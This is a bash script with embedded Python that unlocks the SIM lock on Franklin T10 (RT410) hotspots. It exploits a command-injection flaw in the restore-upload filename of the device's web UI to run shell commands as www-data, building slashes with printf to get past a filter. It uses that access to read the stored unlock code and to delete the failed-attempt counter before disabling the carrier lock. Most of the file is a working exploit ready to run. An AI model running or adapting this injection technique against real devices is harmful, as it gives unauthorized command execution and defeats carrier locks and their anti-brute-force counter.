#!/bin/bash
# unlock_t10.sh - SIM-lock helper for Franklin T10 (RT410) hotspots.
# Only use this on a device you own. See README.md for the background.
#
# Usage:
#   T10_PASSWORD=<admin pw> ./unlock_t10.sh probe     # test command execution
#   T10_PASSWORD=<admin pw> ./unlock_t10.sh status    # show SIM-lock state
#   T10_PASSWORD=<admin pw> ./unlock_t10.sh reveal    # 1 wrong code -> read expected code
#   T10_PASSWORD=<admin pw> ./unlock_t10.sh apply <code>   # disable SIM lock
#
# Environment:
#   T10_IP        device address   (default: 192.168.0.1)
#   T10_PASSWORD  admin password   (default: admin, the factory password)
set -u

IP="${T10_IP:-192.168.0.1}"
ADMIN_PW="${T10_PASSWORD:-admin}"
ADMIN_PW_SRC=$([ -n "${T10_PASSWORD:-}" ] && echo "T10_PASSWORD" || echo "factory default 'admin'")
COOKIE="$(mktemp)"
BACKUP="$(mktemp)"
REQ="$(mktemp)"
trap 'rm -f "$COOKIE" "$BACKUP" "$REQ"' EXIT

usage() {
  sed -n '2,20p' "$0" | grep '^#' | sed 's/^# \{0,1\}//'
  exit "${1:-0}"
}

die() { echo "error: $*" >&2; exit 1; }

# --- basic API helpers -------------------------------------------------------

api() { # api <cgi name> <json body>
  curl -sS --max-time 15 -b "$COOKIE" \
    -H 'Content-Type: application/json' --data "$2" \
    "http://$IP/cgi-bin/$1"
}

login() {
  curl -sS --max-time 10 -c "$COOKIE" -o /dev/null "http://$IP/" || die "device not reachable at $IP"
  local res
  res=$(curl -sS --max-time 10 -b "$COOKIE" -c "$COOKIE" \
        -H 'Content-Type: application/json' \
        --data "{\"command\":\"log_in\",\"params\":{\"password\":\"$ADMIN_PW\"}}" \
        "http://$IP/cgi-bin/login.cgi")
  echo "$res" | grep -q 'S_LOGIN' || die "login failed with password from $ADMIN_PW_SRC: $res
(wrong password? after 5 bad attempts the web UI locks for 3 minutes)"
}

download_backup() {
  curl -sS --max-time 60 -b "$COOKIE" \
    "http://$IP/cgi-bin/settings.device-backup_and_restore.cgi?command=backup" \
    -o "$BACKUP" || die "backup download failed"
  [ -s "$BACKUP" ] || die "empty backup"
}

# Run a shell command on the device (as www-data) and print its output.
# The web UI passes the upload filename to a shell unquoted, so $(...) in the
# filename is executed. Literal "/" is not allowed in the filename (it is also
# used as a path), so slashes are rebuilt at runtime with printf '\057'.
# Command output is sent to the CGI's stdout via /proc/$PPID/fd/1.
devcmd() {
  python3 - "$1" "$BACKUP" "$IP" "$COOKIE" "$REQ" <<'PY'
import subprocess, sys
cmd, backup, ip, cookie, req = sys.argv[1:6]
cmd = cmd.replace('/', '${P}')          # no literal slash in the filename
fn = ("$(P=$(printf '\\057')&&exec>${P}proc${P}${PPID}${P}fd${P}1&&"
      + cmd + "&&true)")
if len(fn) >= 500:
    sys.exit(f'error: command too long for the filename ({len(fn)} chars)')
B = '----BOUNDARYXYZ'
data = open(backup, 'rb').read()
body = (f'--{B}\r\nContent-Disposition: form-data; name="restore_file"; '
        f'filename="{fn}"\r\nContent-Type: application/octet-stream\r\n\r\n'
        ).encode() + data + f'\r\n--{B}--\r\n'.encode()
open(req, 'wb').write(body)
r = subprocess.run(['curl', '-sS', '--max-time', '30', '-b', cookie,
                    '-H', f'Content-Type: multipart/form-data; boundary={B}',
                    '--data-binary', '@' + req,
                    f'http://{ip}/cgi-bin/file_send.cgi?command=user_cfg_restore'],
                   capture_output=True, text=True)
out = r.stdout
for marker in ('Content-type:', '{\n    "msg"'):
    if marker in out:
        out = out.split(marker)[0]
print(out, end='')
PY
}

# --- commands ---------------------------------------------------------------

cmd_probe() {
  devcmd 'id'
}

cmd_status() {
  api 'settings.mobile_network-sim.cgi' \
      '{"command":"load_simlock_enable","params":null}'
  echo
}

cmd_reveal() {
  echo "This submits ONE wrong unlock code."
  echo "2 wrong codes are allowed; the 3rd reboots the device."
  printf 'Continue? [yes/no] '
  read -r answer
  [ "$answer" = yes ] || die "aborted"

  api 'settings.mobile_network-sim.cgi' \
      '{"command":"save_simlock_enable","data":{"security_code":"00000000","simlock_enable":"off"}}'
  echo
  echo "--- expected code ---"
  devcmd 'cat /var/tmp/check_simlock_security'
  echo "---"
  # clear the failure counter so later mistakes cannot lock the device
  devcmd 'rm -f /var/www/session/simlock_security_fail_count'
  echo "(failure counter cleared)"
}

cmd_apply() {
  local code="${1:-}"
  [ -n "$code" ] || die "usage: $0 apply <code>"
  api 'settings.mobile_network-sim.cgi' \
      "{\"command\":\"save_simlock_enable\",\"data\":{\"security_code\":\"$code\",\"simlock_enable\":\"off\"}}"
  echo
  cmd_status
}

# --- main -------------------------------------------------------------------

case "${1:-}" in
  probe)  login; download_backup; cmd_probe ;;
  status) login; cmd_status ;;
  reveal) login; download_backup; cmd_reveal ;;
  apply)  login; cmd_apply "${2:-}" ;;
  -h|--help|help) usage 0 ;;
  *) usage 1 ;;
esac
